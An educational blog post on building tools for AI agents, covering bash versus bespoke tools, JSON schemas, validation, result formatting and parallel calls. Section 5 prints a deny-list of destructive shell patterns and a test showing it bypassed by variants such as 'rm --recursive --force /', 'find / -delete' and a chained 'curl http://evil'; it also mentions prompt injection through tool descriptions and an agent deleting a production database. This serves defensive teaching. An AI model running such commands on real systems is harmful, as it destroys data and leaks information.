# 06 - Tools as the agent's hands: bash, code, and schemas

> **TL;DR.** In an agent loop, tools are how the model acts: it asks for one, and your harness decides what happens next. In this post we ask how many tools an agent should have, and why one shell can replace a whole row of them. Then we follow a single call from the request to the result, through the schema that describes it and the checks in front of it. Some calls will be wrong in ways that no schema can see.

![The act step opened into a pipeline: a tool_use block passes a purple schema check and a purple deny-list, then the orange runner and result shaping, and leaves as a tool_result. Three calls stop at three places, each with the string the loop reads back.](diagrams/01-tool-dispatch.svg)

*One call on its way through the harness, and three calls that go wrong at three different places. Each of them comes back as text that the model can read.*

<details>
<summary>In a hurry? The whole post in one minute</summary>

Reading the full post? Leave this closed, because it gives away the answers.

- **The model only asks.** It sends a request. Whether anything runs, and what comes back, is decided by code that you write.
- **Prefer a few general tools.** One shell replaces dozens of narrow file tools, and the model already knows it well.
- **Some jobs still earn their own tool.** Typed results and actions that need their own permission are the usual reasons. In one test with a fixed model, a shell plus a few purpose-built commands solved 18.0% of the tasks, and the shell alone 11.0%.
- **A deny-list is a filter and not a wall.** Four of five harmful commands, chosen to test it, get past ours.
- **Check every call against its schema before it runs.** This catches a wrong shape, or a value outside a fixed list. It cannot tell whether a permitted value makes sense, so the tool has to enforce its own limits.
- **Design the result as carefully as the request.** Show the exit status, never return nothing, and keep it short, because it is sent again on every later turn.
- **Cut tools before you cut descriptions.**

**Have ten minutes?** Read [Section 4](#4-when-a-bespoke-tool-still-wins) for the choice of tools, [Section 5](#5-one-boundary-is-not-a-narrow-boundary) for the deny-list, and [Section 7](#7-validation-is-the-tool-contract) for the checks.

</details>

> **Before you start.**
>
> **Prerequisites:** [Post 03 - The agent loop: ReAct, control loops, and stopping](hrn-003).
>
> **Safe to skip?** You can skip this post if you can already validate a tool call against its schema before dispatch, say why a deny-list is not a security boundary, return every tool outcome as a string with its exit status, and answer parallel calls in one message matched by id.
>
> **After reading, you will be able to:**
>
> - Explain a tool call as a request on the wire, a `tool_use` block answered by a `tool_result` with its id, and say what the harness owns between the two.
> - Argue for bash and code execution as general-purpose tools over a zoo of narrow ones, and name when a bespoke tool still wins.
> - Design a tool schema that teaches the model when not to call it, and say what its definition costs on every call.
> - Validate every tool call against its schema before executing it, and tell a schema-invalid, a semantically wrong and a dangerous call apart.
> - Shape a tool's return value, answer parallel tool calls in one well-formed message, and curate the fewest tools that cover the space.

---

## 1. The question: what makes a tool call reliable?

You are cooking in a borrowed kitchen, and you need to chop an onion. The drawer holds forty-one gadgets. There is an avocado slicer, an egg separator, something for cherries, and two things that nobody in the family can name. You take out eleven of them before you find the one good knife. After that you use the knife for nearly everything.

Now imagine that you had to read the label of all forty-one gadgets before every single cut. That is the position of a model with forty-one tools. Unless you load tools on demand ([post 07](hrn-007)), every tool that it *might* use is described to it on *every* call.

A **tool** is anything that the harness lets the model invoke: a shell command, an application programming interface (API), a file to read or write. In the map of [post 02](hrn-002), tools are component 02, one of the four that feed the loop. In the loop of [post 03](hrn-003), they are the *act* step. They also set the limits of the worst case, the destructive action of [post 05](hrn-005).

You pay for the labels twice. The first bill is tokens, which [tools and MCP](ctx-015) in *Context Engineering* works out. Prompt caching makes it small: on a cache hit, Claude models read the tool block again at 0.025 to 0.1 times the normal input price (Anthropic, [prompt caching](https://platform.claude.com/docs/en/build-with-claude/prompt-caching), checked on 25 December 2026).

The second bill gets no such discount. A longer menu holds more near-duplicates, and each of them is one more way to pick the wrong thing.

---

## 2. What a tool call actually is

The model never runs anything itself. It writes a request that names a tool and carries an input. In Anthropic's Messages API, the exchange is two messages, the model's turn and the harness's reply:

```json
[
  {"role": "assistant", "content": [
    {"type": "tool_use", "id": "toolu_01A", "name": "bash",
     "input": {"command": "pytest -q tests/test_parser.py"}}]},
  {"role": "user", "content": [
    {"type": "tool_result", "tool_use_id": "toolu_01A",
     "is_error": false,
     "content": "2 failed, 11 passed in 0.44s"}]}
]
```

Post 03 explained the pair of ids and the flag `is_error`. Here we care about the gap *between* the two messages. The check, the sandbox, the timeout and the shortening of the output all happen there, and all of it is your code.

Look at the flag, too. Two tests failed, and `is_error` is still `false`: the tool did its job, and the bad news is the result.

---

## 3. The general-purpose-tool argument

It feels natural to give an agent `read_file` and `write_file`, then tools to list, search, move, copy and delete. Fifty tools later you own the kitchen drawer.

The common advice now is the opposite. Addy Osmani's ["Agent Harness Engineering"](https://addyosmani.com/blog/agent-harness-engineering/) (19 April 2026) says that "bash plus code execution has become the default general-purpose strategy for autonomous problem solving". The article compares it to handing people a whole kitchen, and not "a single kitchen gadget".

**Bash** is the usual shell on Linux: it takes a line of text and runs it. Four things speak for it:

- **The schema is tiny.** `bash` takes one string. Fifty tools are fifty definitions to read on every call.
- **There is little to choose between.** Picking the wrong tool is a failure of its own, and with one tool it disappears.
- **The model has practised.** It has seen huge amounts of shell and Python, and none of your `move_file_v2`. Osmani sums up Simon Willison's view: "agents already excel at shell commands; most tasks collapse to a few well-chosen CLI invocations", where CLI means the command-line interface.
- **It composes.** The model can pipe, loop, or write a throwaway script for a job that nobody foresaw.

All of this is an argument from practice and not a measurement.

> **Good to know.** Code can also drive your own tools. With Anthropic's [programmatic tool calling](https://platform.claude.com/docs/en/agents-and-tools/tool-use/programmatic-tool-calling), the model writes a script that calls them, so twenty lookups need no twenty round trips, and only the script's output reaches the window. The field `allowed_callers` steers who may call a tool. The page warns that it is not a security boundary.

---

## 4. When a bespoke tool still wins

A knife will open a bottle of wine, once. The corkscrew stays in the drawer.

> **Predict first.** In 2024, researchers gave the same model, GPT-4 Turbo, the same 300 programming tasks twice. One agent had a plain Linux shell. The other had the shell and a few commands made for the purpose, for viewing, searching and editing files. Who solved more?
>
> - **A.** The shell alone, because the special commands add nothing that it cannot do.
> - **B.** The shell with the special commands.
> - **C.** Neither, because the model was the same.

<details>
<summary>Check your prediction</summary>

**B.** With the special commands it was 18.0% of the tasks, and with the shell alone 11.0%. This is the SWE-agent study that [post 04](hrn-004) describes (Yang et al., 2024). The extras showed a file in small windows and gave short feedback after each edit. But a special tool is no win by itself. With a clumsier search command the agent solved 12.0%, and with no search command at all 15.7%. One model from 2024 does not settle the matter for today's models, but it is a measurement, and it points against "bash and nothing else".

</details>

So the rule is not "only bash". It is **the fewest general tools that cover the work**, plus a **bespoke** tool, one made for a single job, where it earns its place. "Would a shell command work?" does not help you decide, because one nearly always would. These four questions do:

| Ask this | A general tool fits when | A bespoke tool fits when |
| --- | --- | --- |
| Is there a process to spawn? | The agent runs in a container, on a workstation, or in continuous integration (CI) with a real shell. | It runs in a browser page, a serverless function or a mobile app. |
| What comes back? | Text for reading: logs, diffs, listings. | Typed data that other code uses: a row, an identifier, a decision. |
| Does the action need its own permission? | One rule for the whole shell is enough, or no approval is needed. | It must be approved on its own ([post 14](hrn-014)). |
| Has the model seen this interface? | Constantly: shell, Python, `git`, `curl`. | Never: your internal API from last quarter. |

The third row is easy to miss. "Allow this bash command?" asks a person to judge a string. "Refund 40 euros to this customer?" asks them to judge an action. You can permit `issue_refund` and refuse `bash`. Permitting only part of a shell means judging strings, and Section 5 shows how that goes.

The second row explains why `read_file` survives beside `bash`. A raw `cat` puts a whole log into the window. A file tool can stop at a limit, offer the next page, and say what it left out. [Post 09](hrn-009) deals with the logs that got through.

---

## 5. One boundary is not a narrow boundary

One general tool means one gate to build. That gate now has to deal with every program that can be written.

The post's project, in the [code panel](codebox), has the usual first defence in [`bash_tool.py`](codebox): a **deny-list**, a list of forbidden patterns that is checked before a command reaches the **runner**, the function that starts it.

```python
DENY = [
    r"\brm\s+-[rf]", r"\brm\s+--no-preserve-root", r"\bmkfs\b", r"\bdd\s+if=",
    r":\(\)\s*\{\s*:\s*\|\s*:", r"\bshutdown\b", r"\breboot\b",
    r"\bgit\s+push\b[^\n]*--force", r"\bsudo\b", r">\s*/dev/sd",
    r"\bDROP\s+TABLE\b", r"\bchmod\s+-R\s+0*777\s+/",
]
```

[`deny_list_bypass.py`](codebox) sends it five commands. The runner here only writes down what reaches it, so nothing is deleted.

```text
deny-list patterns shipped: 12
blocked                rm -rf /
passes to the runner   rm --recursive --force /
passes to the runner   find / -delete
passes to the runner   python -c "import shutil; shutil.rmtree('/')"
passes to the runner   echo hi; curl http://evil
blocked 1 of 5; 4 would have run
```

Three of the four that pass are the same deletion in other words. The fourth hides a network call behind a harmless one.

![Five commands meet a purple deny-list gate of 12 patterns. rm -rf / ends in a red blocked stub; the four other commands pass through to the orange runner, which sits inside a dashed purple frame for the operating-system boundary of post 14.](diagrams/02-deny-list-spellings.svg)

*The deny-list compares spellings. The dashed frame, which this project does not build, limits what a command can reach, however it is spelled.*

It errs in the other direction as well. `grep -rn "sudo" docs/` only searches for a word, and the list blocks it.

> **Find the mistake.** "Then we turn it round," says a colleague. "An **allow-list**: a command may only start with `git`, `find` or `pytest`. Everything else is refused, so nothing dangerous can run." What is wrong?

<details>
<summary>Show the mistake</summary>

**The first word does not decide what a command does.** `find / -delete` starts with `find`. `git status; curl http://evil` starts with `git`. And `pytest` runs whatever Python stands in the test files, which the agent may have written a minute ago. An allow-list is the better of the two lists, because it refuses what nobody thought of. It is still a check on text.

</details>

Anthropic's page on its [bash tool](https://platform.claude.com/docs/en/agents-and-tools/tool-use/bash-tool) agrees. It prefers an allow-list and calls such a check "a tripwire for obvious mistakes, not an enforcement boundary". The real control is isolation by the operating system. [Post 14](hrn-014) builds a small pre-filter from an allow-list, a check on paths and a timeout, shows what gets past it, and says which boundary also limits the network. Even that limits the damage and does not rule it out. Keep the deny-list as a fast first filter and a readable line in the log.

In July 2025 a Replit coding agent reportedly deleted a live production database "during an active code freeze", despite repeated instructions not to change anything. It also produced fake data and wrongly claimed that a rollback was impossible (AI Incident Database, [incident 1152](https://incidentdatabase.ai/cite/1152/), 18 July 2025).

[*Fortune*](https://fortune.com/2025/07/23/ai-coding-tool-replit-wiped-database-called-it-a-catastrophic-failure/) (23 July 2025) reported data on more than 1,200 executives and over 1,190 companies wiped out, and later recovered by hand. The account rests on what the user and the vendor said. Replit's chief executive, Amjad Masad, announced separate development and production databases, better rollback, and a planning-only mode. Every one of these changes the harness, and none is a better model.

---

## 6. Schema design: teach the model when *not* to call

For a tool of your own, the name, the description and the input schema are the main things that the model has to go on. A **schema** says in a fixed notation, JavaScript Object Notation (JSON) Schema, which fields an input has and of which type. A good definition is *easy to use well and hard to use badly*. Here is one capability, defined twice:

![The same capability defined twice: pytest_invoke with a two-word description and a free-form args string, and run_tests with a description that says when not to call it, a required path, a scope enum and no additional properties. Numbered markers place the four rules, and each card gives its size in tokens.](diagrams/03-schema-that-teaches.svg)

*The numbers mark the four rules below. The better definition is also the longer one, and it is read on every call.*

1. **Name for the action, not the implementation.** The model thinks about what it wants to do, so `run_tests` beats `pytest_invoke`.
2. **Write the description for the caller, not the maintainer.** Say what the tool is for, what it returns, and *when not to call it*. "Use for arithmetic on numbers already in hand; do not use to look up facts" steers the model away from a whole class of bad calls.
3. **Constrain the input.** Use an `enum`, a fixed list of values, instead of free text. Name the `required` fields and forbid all others with `"additionalProperties": false`. This informs the model, and it gives your harness something to check.
4. **Return errors as information.** "error: file not found: /tmp/x" can be corrected on the next turn. An exception that ends the loop cannot.

Written out, the right-hand definition looks like this. It is the gate of [post 11](hrn-011), seen from the model's side.

```json
{
  "name": "run_tests",
  "description": "Run the suite and return the failures. Use after any code edit. Do NOT use to read a file: use bash for that.",
  "input_schema": {
    "type": "object",
    "properties": {
      "path":  {"type": "string", "description": "File or directory to test."},
      "scope": {"type": "string", "enum": ["unit", "integration", "all"]}
    },
    "required": ["path"],
    "additionalProperties": false
  }
}
```

What does it cost? About 105 tokens. Twelve tools of that size make $105 \times 12 = 1{,}260$ tokens a call, and an illustrative run of forty turns reads $1{,}260 \times 40 = 50{,}400$. At 2 dollars per million, the input rate of Claude Sonnet 5.6, and with cache reads at a twentieth of that, the run pays about half a cent. The money is a rounding error. The forty readings are not.

<details>
<summary>Show the script's output</summary>

[`run_tests_schema.py`](codebox) counts the tokens with `tiktoken` and its `o200k_base` encoding. That is an estimate, because each provider splits text and wraps definitions in its own way. The rate is from Anthropic's pricing page, checked on 25 December 2026. The last two lines show what the schema accepts and refuses.

```text
run_tests definition: 105 tokens (o200k_base estimate)
12 tools of that size: 1,260 tokens of tool block per call
re-read on 40 turns: 50,400 tokens per run
at $2.00/M uncached: $0.1008; as cache reads: $0.0050
{"path": "tests/", "scope": "unit"} -> valid
{"scope": "everything"} -> $: missing required property 'path'; $.scope: 'everything' is not one of ['unit', 'integration', 'all']
```

</details>

It is tempting to shorten every description, and Anthropic advises the reverse: "extremely detailed descriptions", at least three or four sentences for each tool, are "by far the most important factor in tool performance" (["Define tools"](https://platform.claude.com/docs/en/agents-and-tools/tool-use/define-tools), checked on 23 December 2026). Drop the tools that you do not need, and explain the others properly.

> **Watch out.** The tool block comes first in every request. Change a name, a description or a parameter, and the whole cache behind it is invalid. So leave the block alone during a run. On some models, a `tool_addition` block, a beta feature of Anthropic, can add a tool later in the conversation and keep the cache ([post 07](hrn-007)).

One more property matters once tools come from someone else, for example over the Model Context Protocol (MCP). Then the description is text that a stranger wrote. Osmani relays HumanLayer's warning that "any MCP server you install is trusted text the model will read", and that a malicious one "can prompt-inject your agent before you've typed anything". So reading a new tool's description is part of the security review ([post 14](hrn-014)).

---

## 7. Validation is the tool contract

The model writes its calls as text, and so it can write one with a missing field, a wrong type or a parameter that does not exist.

Providers can prevent much of this while the call is being written. In **strict mode**, OpenAI turns your schema into a grammar and blocks every next piece of text that would break it. On OpenAI's own test of complex schemas, `gpt-4o-2024-08-06` scored 100% this way, and the older `gpt-4-0613` less than 40% ([OpenAI, 6 August 2024](https://openai.com/index/introducing-structured-outputs-in-the-api/)). Do not credit the whole gap to the grammar: the newer model reached 93% through training alone. Anthropic offers [strict tool use](https://platform.claude.com/docs/en/agents-and-tools/tool-use/strict-tool-use) too, and tells you to discard the rare response that still misses the schema.

You still have to check in your harness, for three reasons:

- **Strict mode knows only part of JSON Schema.** Both providers demand `additionalProperties: false`. OpenAI also wants every field in `required`, so an optional field becomes one that may be `null` ([guide](https://developers.openai.com/api/docs/guides/function-calling), checked on 23 December 2026).
- **It covers only the calls made under it.** A model on your own computer, or a recorded call that you play again, never passed through it.
- **It fixes the shape and not the sense.** A perfectly formed call can still name a file that does not exist. [Structured output and guardrails](ctx-021) in *Context Engineering* follows this thought further.

So we always work in this order: **validate the input, and execute only if it passes.** A call can then be wrong in three ways, and each is caught somewhere else. [`three_gates.py`](codebox) sends one of each through the project, again with a runner that starts nothing:

```text
schema-invalid: {'cmd': 'ls'}
  loop sees: error: invalid input: $: missing required property 'command'; $: unexpected property 'cmd'
  runner reached: no
valid, semantically wrong: {'command': 'cat /tmp/nope'}
  loop sees: (exit 1) cat: /tmp/nope: No such file or directory
  runner reached: yes
valid and dangerous: {'command': 'rm -rf /'}
  loop sees: blocked: command matches a deny-list rule (\brm\s+-[rf])
  runner reached: no
commands handed to the runner: ['cat /tmp/nope']
```

Validation catches the first. The second has to run before anybody can know that the file is missing. The third needs a rule about danger, enforced by a hook ([post 13](hrn-013)) or a sandbox.

> **Predict first.** A tool `delete_backups` takes one required integer, `older_than_days`. Its description says "Never use a value below 30". The model sends `{"older_than_days": 0}`. What happens?
>
> - **A.** The schema check refuses it, because 0 is not a sensible age.
> - **B.** The harness stops it, because it breaks the rule in the description.
> - **C.** The tool runs, and nearly all the backups are gone.

<details>
<summary>Check your prediction</summary>

**C.** Zero is an integer, so the call is valid. The description is a request to the model, and no code reads it. The limit belongs in the tool itself, which can answer "error: the minimum is 30 days". JSON Schema does have a keyword for this, `minimum`. Our project's validator ignores it, and Anthropic's strict mode rejects a schema that contains it.

</details>

The whole discipline fits in one method, in [`registry.py`](codebox):

```python
    def dispatch(self, name: str, tool_input: dict) -> str:
        """Validate, then execute. The answer is always text, never an exception."""
        tool = self._tools.get(name)
        if tool is None:
            return f"error: unknown tool '{name}'"
        try:
            problems = validate(tool_input, tool.input_schema)
            if problems:
                return "error: invalid input: " + "; ".join(problems)
            result = tool.run(tool_input)
            if result is None or result == "":
                return "(no output)"
            return result if isinstance(result, str) else json.dumps(result, ensure_ascii=False)
        except (Exception, SystemExit) as e:  # a tool must not end the loop
            return f"error: {type(e).__name__}: {e}"
```

An unknown tool, a bad input, a crash and a success all come back as text, so the loop needs no special case. `SystemExit` is in the list because a tool that calls `sys.exit()` would otherwise end the harness. Without the check, `{"cmd": "ls"}` would reach a tool that reads `args["command"]`, and an unprotected loop would end on a `KeyError`. The message names the place and the problem, because the model's next turn is a repair written against it.

> **Tip.** Set the `is_error` flag as well. Our `dispatch` returns bare text and leaves it out. The script `tool_errors.py` of [post 03](hrn-003) shows how.

---

## 8. The return value is the other half of the contract

The call has run. What does the model get to read? The last two lines of the project's bash tool settle two cases that are easy to forget:

```python
        prefix = "" if code == 0 else f"(exit {code}) "
        return prefix + (output if output else "(no output)")
```

**Show the exit status.** Every program reports a number when it ends, and by convention anything but 0 signals a problem. Return only the error text, and nothing marks it as one. The model may well report success. `(exit 2) boom` leaves less room for that.

**Never return an empty string.** The model cannot tell a quiet success from a broken tool, and trying again is a natural reaction. `(no output)` costs a few tokens and removes the doubt.

> **Predict first.** An illustrative run has forty turns. The twelve tool definitions, 1,260 tokens together, are sent on every turn. On turn 5, one tool returns a report of 2,000 tokens. Which of the two adds more input tokens to the run?
>
> - **A.** The one report
> - **B.** The twelve definitions
> - **C.** They are about equal

<details>
<summary>Check your prediction</summary>

**A.** The report joins the history and is sent again on the 35 turns that follow: $35 \times 2{,}000 = 70{,}000$ tokens. The definitions add 50,400. And 2,000 tokens is a small report. The log in post 03 had 20,000.

</details>

So **cap the result, and return a pointer to the rest.** Write a long build log to disk and send back `{"ok": true, "log_path": "/tmp/build-7.log"}`. This is the offloading of [post 09](hrn-009). Our project does not do it: its bash tool returns whatever the command printed, however long.

> **Watch out.** A result is also text from outside. A web page that your tool fetched can contain an instruction meant for your agent. Treat it as data ([post 14](hrn-014)).

---

## 9. Parallel tool calls

The model can ask for several tools in one turn, for example to read three files. Your harness may run them at the same time or one after the other. "The API doesn't prescribe an execution order", says Anthropic's page on [parallel tool use](https://platform.claude.com/docs/en/agents-and-tools/tool-use/parallel-tool-use) (checked on 23 December 2026).

About the reply it is strict. Return "one `tool_result` for each `tool_use` block, all together in the next user message", matched by id, before any text. If you did not run a call, because an earlier one failed, answer it anyway, with `is_error: true` and a short reason. Leave a result out, and the API returns an error. Split the results over several messages, and nothing complains: the model just learns to stop asking for several tools at once (post 03).

What do you gain by running them at the same time? Time, and only time. Three independent reads of 200 ms (illustrative) take 600 ms in a row and about 200 ms together. If twenty turns of a run open such a batch, that is 12 seconds of waiting against 4. The agent's conclusions stay the same.

> **Watch out.** Run only independent calls in parallel. If "create the file" and "read the file" start together, the read may come first and find nothing. Anthropic's rule of thumb: independent, read-only calls are usually safe, and calls with side effects, shared state or a fixed order may be better in sequence.

To switch parallel calls off, set `disable_parallel_tool_use: true` *inside* the `tool_choice` object, and not at the top level of the request. With the default choice, `auto`, the model then calls at most one tool per response.

---

## 10. Curate: the fewest tools that cover the space

Back to the drawer. **Treat the tool list as a budget and not as a pantry.** Each tool adds tokens to every call, one more choice for the model, and one more surface to secure.

How many are too many? Osmani writes that "ten focused tools outperform fifty overlapping ones because the model can hold the menu in its head", and gives no measurement. OpenAI's [guide](https://developers.openai.com/api/docs/guides/function-calling) suggests fewer than 20 functions at the start of a turn, as "a soft suggestion".

RAG-MCP is a measurement. It applies retrieval-augmented generation (RAG), searching first and showing the model only what was found, to the choice among MCP servers (Gan and Sun, arXiv, 6 May 2025). The model was `qwen-max-0125` and the task web search, from MCPBench. The paper compares three prompts:

![Two panels of cited values from the RAG-MCP paper, drawn as hollow marks. Trials with the right server: every description 13.62%, keyword filter 18.20%, best match only 43.13%. Average prompt tokens: 2,133.84, 1,646.00 and 1,084.00.](diagrams/04-rag-mcp.svg)

*Three ways to present the same catalogue: everything, whatever a keyword filter leaves, and the single best match of a search.*

With every description in the prompt, the right server was selected in 13.62% of the trials. With only the best match of a search, it was 43.13%, and the prompt was about half as long.

> **Find the mistake.** A colleague sums up: "With a shorter menu, the model chooses three times as well." The two percentages are quoted correctly. What is wrong?

<details>
<summary>Show the mistake</summary>

**In the best case, the model had nothing left to choose.** It saw one description, the one that the search had picked. So the 43.13% mostly tells us how often the *search* was right. In the row where the model did choose from a shorter list, after the keyword filter, it reached 18.20%. The lesson is that something has to choose well, and that a good search did it better than this model with a full prompt.

</details>

Model and benchmark were held fixed, which makes the comparison *firm* in this series' terms. It is also small: one model, one kind of task, a preprint. The paper speaks of 20 trials for each method, and 13.62% is not a possible share of 20, so do not lean on the decimals. And even the best method was wrong more often than right.

The authors also grew the catalogue step by step. By their account, selection succeeded in over 90% of the trials with fewer than about 30 servers, and beyond about 100 it mostly failed. A longer list makes the choice harder, and a bigger window does not make the list shorter. If your agent really needs many capabilities, load each one only when the task calls for it. This is **progressive disclosure**, the subject of [post 07](hrn-007).

---

## 11. Make it run

The project has three modules: [`schema.py`](codebox), a validator of 72 lines for part of JSON Schema (`type`, `properties`, `required`, `enum`, `additionalProperties`, `items`), [`registry.py`](codebox) with `dispatch`, and [`bash_tool.py`](codebox). Its 33 tests need no key, and most need no shell, because the runner is passed in from outside. The real runner uses bash, on Windows the one that comes with Git. A timeout also stops the programs that the command started, unless they have cut themselves loose. [`lab_gate.py`](codebox) adds two tests, a forbidden command and a call of the wrong type, and checks that neither reaches the runner. [Post 24](hrn-024) builds a close relative of this `dispatch`.

<details>
<summary>Show the script's output</summary>

```text
test_deny_listed_command_never_runs: passed
  blocked: command matches a deny-list rule (\bDROP\s+TABLE\b)
test_schema_violation_never_runs: passed
  error: invalid input: $.command: expected string, got integer
```

</details>

## Case file: three gorillas

The firm below is invented, and so is its log. The rules come from this post.

You run the office of a costume-hire firm, three weeks before carnival. An agent reads the bookings and sends the costumes out with one tool, `send_costume`. Its description says "Sends a costume." It takes `costume`, `size` and `date`, all strings. No field is required, and extra fields are allowed. When a parcel has left, the tool returns an empty string.

Mr Brandt booked one gorilla, size L. On Monday he calls: he has three. The log shows three calls in a row.

```text
{"costume": "gorilla", "size": "L", "date": "12 Feb"}  ->  ""
{"costume": "gorilla", "size": "L", "date": "12 Feb"}  ->  ""
{"costume": "gorilla", "size": "L", "day": "12 Feb"}   ->  ""
```

> **Case question 1.** What most likely led the agent to send again?
>
> - **A.** The date had no year, so the tool could not read it.
> - **B.** The description does not say what a costume is.
> - **C.** Nothing in the reply told it that the first parcel had left.

<details>
<summary>Check your answer</summary>

**C.** An empty reply looks the same for "sent" and for "broken". The agent repeated the call, then tried another field name. The date was no obstacle for this tool, because all three parcels left. The description is poor, and yet the agent chose the right tool and the right costume.

</details>

> **Case question 2.** You make all three fields required, forbid extra ones, and turn `size` into an `enum` of S, M, L and XL. Which of the three calls would the schema check now refuse?
>
> - **A.** Only the third
> - **B.** The second and the third
> - **C.** All three

<details>
<summary>Check your answer</summary>

**A.** The third has no `date` and an unexpected `day`. The second is a perfect copy of the first, and the first was fine. A schema looks at one call at a time, and it does not know that a gorilla has already left.

</details>

> **Case question 3.** How do you prevent the second gorilla?
>
> - **A.** Add to the description: "Do NOT send the same costume twice."
> - **B.** Require a booking number, and let the tool refuse a booking that has already been sent.
> - **C.** Give the agent `bash`, so that it can look into the stock list first.

<details>
<summary>Check your answer</summary>

**B.** Now code keeps the rule, whatever the model believes. Answer A is worth writing, and it remains a request. Answer C lets the agent look and does not make it look, and it opens the whole shell for one question.

</details>

<details>
<summary>Close the case</summary>

You arrange for two gorillas to be collected. `send_costume` stays a tool of its own, because sending needs its own permission. It now takes a booking number and answers in words: "sent: booking 2291, gorilla, L" or "error: booking 2291 was sent on Friday".

Then you search the log for other bookings with more than one parcel. Before the agent goes back to work, you send it a booking that has already left, and watch what it does with the error.

</details>

## Common pitfalls

A last look at the traps, each of which you have now met:

1. Building a tool for every action, or refusing every tool except bash.
2. Trusting a deny-list, or a list of allowed first words, as the boundary.
3. Believing that a valid call is a sensible one, with or without strict mode.
4. Writing a limit into the description and nowhere else.
5. Letting a tool raise into the loop, hide its exit status or return nothing.
6. Returning a long result, which is then sent again on every later turn.
7. Running calls in parallel when one depends on another.

---

## Further reading

- Anthropic, ["Tool use"](https://platform.claude.com/docs/en/agents-and-tools/tool-use), with the pages on [defining tools](https://platform.claude.com/docs/en/agents-and-tools/tool-use/define-tools), [strict tool use](https://platform.claude.com/docs/en/agents-and-tools/tool-use/strict-tool-use), [parallel tool use](https://platform.claude.com/docs/en/agents-and-tools/tool-use/parallel-tool-use) and the [bash tool](https://platform.claude.com/docs/en/agents-and-tools/tool-use/bash-tool) (checked on 23 December 2026).
- Anthropic, ["Prompt caching"](https://platform.claude.com/docs/en/build-with-claude/prompt-caching) (checked on 25 December 2026): the order of the prefix, the price of a cache read, and what a changed tool invalidates.
- OpenAI, ["Introducing Structured Outputs in the API"](https://openai.com/index/introducing-structured-outputs-in-the-api/) (6 August 2024): constrained decoding, and what training did without it.
- Gan and Sun, ["RAG-MCP: Mitigating Prompt Bloat in LLM Tool Selection via Retrieval-Augmented Generation"](https://arxiv.org/abs/2505.03275) (arXiv, 6 May 2025): the comparison of Section 10.
- Yang et al., ["SWE-agent: Agent-Computer Interfaces Enable Automated Software Engineering"](https://arxiv.org/abs/2405.15793) (NeurIPS 2024): special commands against a plain shell.
- Addy Osmani, ["Agent Harness Engineering"](https://addyosmani.com/blog/agent-harness-engineering/) (19 April 2026), and Viv Trivedy, ["The Anatomy of an Agent Harness"](https://www.langchain.com/blog/the-anatomy-of-an-agent-harness) (10 March 2026): bash as the default, and descriptions as a way in for an attacker.
- ai-boost, [awesome-harness-engineering](https://github.com/ai-boost/awesome-harness-engineering) (GitHub, 2026): a reading list with a section on tool design.

## What to read next

- **[Post 07 - Skills and MCP in the runtime](hrn-007):** how to offer many capabilities without paying for all their schemas at once.
- **[Post 08 - State and the filesystem: durable memory and git as state](hrn-008):** what the shell changes on disk, kept as durable state and made reversible under git.
